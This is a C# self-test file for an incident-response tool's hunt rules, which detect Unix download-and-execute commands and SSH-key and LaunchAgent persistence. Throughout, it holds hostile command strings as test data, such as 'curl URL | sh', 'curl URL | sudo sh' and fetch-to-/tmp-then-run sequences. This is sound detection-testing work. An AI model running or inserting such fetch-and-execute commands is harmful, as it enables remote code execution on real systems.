#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation.Normalizers;

namespace IR_Collect.Tests
{
    public static partial class IRCollectSelfTests
    {
        private static bool R8Commands(string[] commands, bool high)
        {
            foreach (string command in commands)
            {
                if ((GuidedHuntPack.MatchSuspiciousUnixCommand(command) == "download-exec") != high) return false;
                if (!R6Periodic(command, high ? "GH-UNIX-PERSIST-001" : "GH-UNIX-PERSIST-003", null)) return false;
            }
            return true;
        }

        private static bool UnixR8_interpreter_stdin_modes()
        {
            return R8Commands(new[] {
                "curl -s http://127.0.0.1:8080/status | python3 -m json.tool > /var/lib/x/status.json",
                "curl -s http://127.0.0.1:8080/api | python3 -c \"import sys,json; print(json.load(sys.stdin)['n'])\"",
                "wget -qO- http://127.0.0.1/metrics | perl -ne 'print if /up/'",
                "curl -s http://127.0.0.1/x | php -r 'echo 1;'",
                ". /etc/default/mon\ncurl -s http://127.0.0.1/api | $JQ .status",
                "curl URL | sh script.sh", "curl URL | ruby -e 'puts 1'",
                "curl URL | python3 -E", "curl URL | perl -p 'print'"
            }, false) && R8Commands(new[] {
                "curl URL | bash -s -- --x", "curl URL | sudo sh", "curl URL | python3",
                "curl URL | python3 -", "curl URL | sh /dev/stdin", "S=sh; curl URL | $S"
            }, true);
        }

        private static bool UnixR8_assignment_nested_substitution()
        {
            return R8Commands(new[] { "x=$(curl http://198.51.100.7/a | sh)" }, true);
        }

        private static bool UnixR8_temporary_assignment_scope()
        {
            return R8Commands(new[] { "S=sh; env S=sha256sum true; curl URL | $S",
                "S=sh; S=sha256sum true; curl URL | $S" }, true) &&
                R8Commands(new[] { "S=sha256sum; S=sh true; curl URL | $S",
                    "S=sha256sum; env S=sh true; curl URL | $S" }, false) &&
                R6Periodic("S=sh\nenv S=sha256sum true\ncurl URL | $S", "GH-UNIX-PERSIST-001", null) &&
                R6Periodic("S=sha256sum\nS=sh true\ncurl URL | $S", "GH-UNIX-PERSIST-003", null);
        }

        private static bool UnixR8_wrapper_inspection_modes()
        {
            return R8Commands(new[] { "curl URL | command -v sh", "curl URL | command -V sh",
                "curl URL | type sh", "curl URL | which sh", "curl URL | sudo -l sh",
                "curl URL | sudo -v sh" }, false) &&
                // With a command, -k only ignores the saved password.
                R8Commands(new[] { "curl URL | sudo -k sh" }, true);
        }

        // Scoped round-8 review: redirections, attached sudo values and shell options taking a value
        // must not erase download-exec; sudo inspection clusters still do not execute.
        private static bool UnixR8_scoped_review_regressions()
        {
            return R8Commands(new[] { "curl URL | sh > /var/log/task.log", "curl URL | sh >/var/log/task.log 2>&1",
                    "curl URL | bash >> /tmp/x.log", "curl URL | sudo -ublack sh", "curl URL | sudo -u black sh",
                    "bash -o nounset -c 'curl URL | sh'", "bash +x -c 'curl URL | sh'", "sh -O extglob -c 'curl URL | sh'",
                    "curl URL | bash -e", "curl URL | sh -ex" }, true) &&
                R8Commands(new[] { "curl URL | sudo -lu black sh", "curl URL | python3 -m json.tool > /tmp/s.json" }, false);
        }

        private static bool UnixR8_passwd_scratch_homes_rejected()
        {
            foreach (string home in new[] { "/tmp", "/var/tmp", "/dev/shm", "/tmp/svc" })
                if (!R8Keys("svc:x:100:100::" + home + ":/bin/sh\n", home, false)) return false;
            // A home of "/" is valid for sshd, so [root]/.ssh/authorized_keys is collected.
            return R8Keys("svc:x:100:100::/:/bin/sh\n", "", true) &&
                R8Keys("svc:x:100:100::/srv/service:/bin/sh\n", "/srv/service", true);
        }

        private static bool UnixR8_fetch_option_arguments()
        {
            foreach (string option in new[] { "-d", "--data", "--data-raw", "--data-binary", "-H", "-A", "-e", "-u", "-x", "-X", "-F", "-T", "-b", "-c", "-K", "-m", "--connect-timeout", "-w", "-r" })
                if (!R8Commands(new[] { "curl " + option + " '-op' URL; sh p" }, false)) return false;
            foreach (string option in new[] { "-e", "--header", "-U", "-t", "-T", "-P", "-a", "-o", "-i", "-B" })
                if (!R8Commands(new[] { "wget " + option + " '-Op' URL; sh p" }, false)) return false;
            return R8Commands(new[] { "wget -o log URL; sh log", "curl --data=-op URL; sh p",
                "curl -d-op URL; sh p" }, false) && R8Commands(new[] {
                "wget -qO /tmp/u URL; sh /tmp/u", "curl -sSo /tmp/u URL; sh /tmp/u",
                "curl -o /tmp/u URL; sh /tmp/u", "curl -o/tmp/u URL; sh /tmp/u",
                "curl --output=/tmp/u URL; sh /tmp/u", "wget -O/tmp/u URL; sh /tmp/u",
                "wget --output-document /tmp/u URL; sh /tmp/u"
            }, true);
        }

        private static bool UnixR8_first_shell_command_only()
        {
            string command = "sh -c 'echo ok' -c 'curl URL | sh'";
            return GuidedHuntPack.MatchSuspiciousUnixCommand(command) != "download-exec" &&
                R6Periodic(command, null, null) && R8Commands(new[] {
                    "bash -c 'curl URL | sh'", "bash -xc 'curl URL | sh'"
                }, true);
        }

        private static bool UnixR8_literal_substitution_quotes()
        {
            return GuidedHuntPack.MatchSuspiciousUnixCommand("sh '$(curl)'") != "download-exec" &&
                R6Periodic("sh '$(curl)'", null, null) &&
                R8Commands(new[] { "sh -c \"$(curl -s URL)\"" }, true);
        }

        private static bool R8Keys(string passwd, string home, bool expected, string keyName = "authorized_keys")
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "[root]" + home + "/.ssh/" + keyName,
                    "command=\"/tmp/x\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl x");
                if (passwd != null) R3Write(root, "[root]/etc/passwd", passwd);
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                var facts = UacPersistenceNormalizer.ToFacts(Path.Combine(root, ArtifactNames.UacPersistenceCsv));
                return R3Has(R3Hunt(facts), "GH-UNIX-SSHKEY-001", "Medium") == expected;
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR8_passwd_authorized_keys()
        {
            foreach (string home in new[] { "/var/opt/gitlab", "/var/lib/jenkins" })
            {
                if (!R8Keys("svc:x:100:100::" + home.ToUpperInvariant() + ":/bin/sh\n", home, true) ||
                    !R8Keys(null, home, false)) return false;
            }
            return R8Keys("root:x:0:0::/root:/bin/sh\n", "/tmp/y/root", false);
        }

        private static bool UnixR8_passwd_keys2_and_index()
        {
            if (!R8Keys("svc:x:100:100::/srv/service:/bin/sh\n", "/srv/service", true, "authorized_keys2")) return false;
            string root = R3Folder();
            try
            {
                const string source = "[root]/var/lib/jenkins/.ssh/authorized_keys";
                R3Write(root, "[root]/etc/passwd", "jenkins:x:100:100::/var/lib/jenkins:/bin/sh\n");
                R3Write(root, source, "command=\"/tmp/x\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl x");
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                UacEvidenceIntake.WriteEvidenceIndex(root, new UacEvidenceMetadata { IsUac = true },
                    new List<EvidenceFile> { new EvidenceFile { RelPath = source } }, new List<string>());
                return File.ReadAllText(Path.Combine(root, ArtifactNames.UacEvidenceIndexCsv)).Contains("\"Persistence\",\"normalized-source\"");
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR8_passwd_bounds_and_validation()
        {
            string valid = "svc:x:100:100::/srv/service:/bin/sh\n";
            string padding = string.Concat(Enumerable.Repeat("# ignored\n", 4095));
            return R8Keys(padding + valid, "/srv/service", true) &&
                R8Keys("# ignored\n" + padding + valid, "/srv/service", false) &&
                R8Keys("a:x:1:1:::/bin/sh\nb:x:2:2::srv/service:/bin/sh\nc:x:3:3::/srv/../srv/service:/bin/sh\n", "/srv/service", false);
        }

        private static bool UnixR8_var_root_launchagent()
        {
            string root = R3Folder();
            try
            {
                const string path = "[root]/var/root/Library/LaunchAgents/a.plist";
                R3Write(root, path, "<plist><dict><key>Label</key><string>l</string><key>ProgramArguments</key><array><string>/tmp/.p/x</string></array></dict></plist>");
                UacPersistenceDeriver.DeriveInto(root, root, new List<string>());
                return UacPersistenceDeriver.IsSupportedSourceRelativePath(path) &&
                    !UacPersistenceDeriver.IsSupportedSourceRelativePath("[root]/tmp/var/root/Library/LaunchAgents/a.plist") &&
                    R3Has(R3Hunt(UacPersistenceNormalizer.ToFacts(Path.Combine(root, ArtifactNames.UacPersistenceCsv))), "GH-UNIX-PERSIST-001", "High");
            }
            finally { TryDeleteDir(root); }
        }
    }
}
#endif
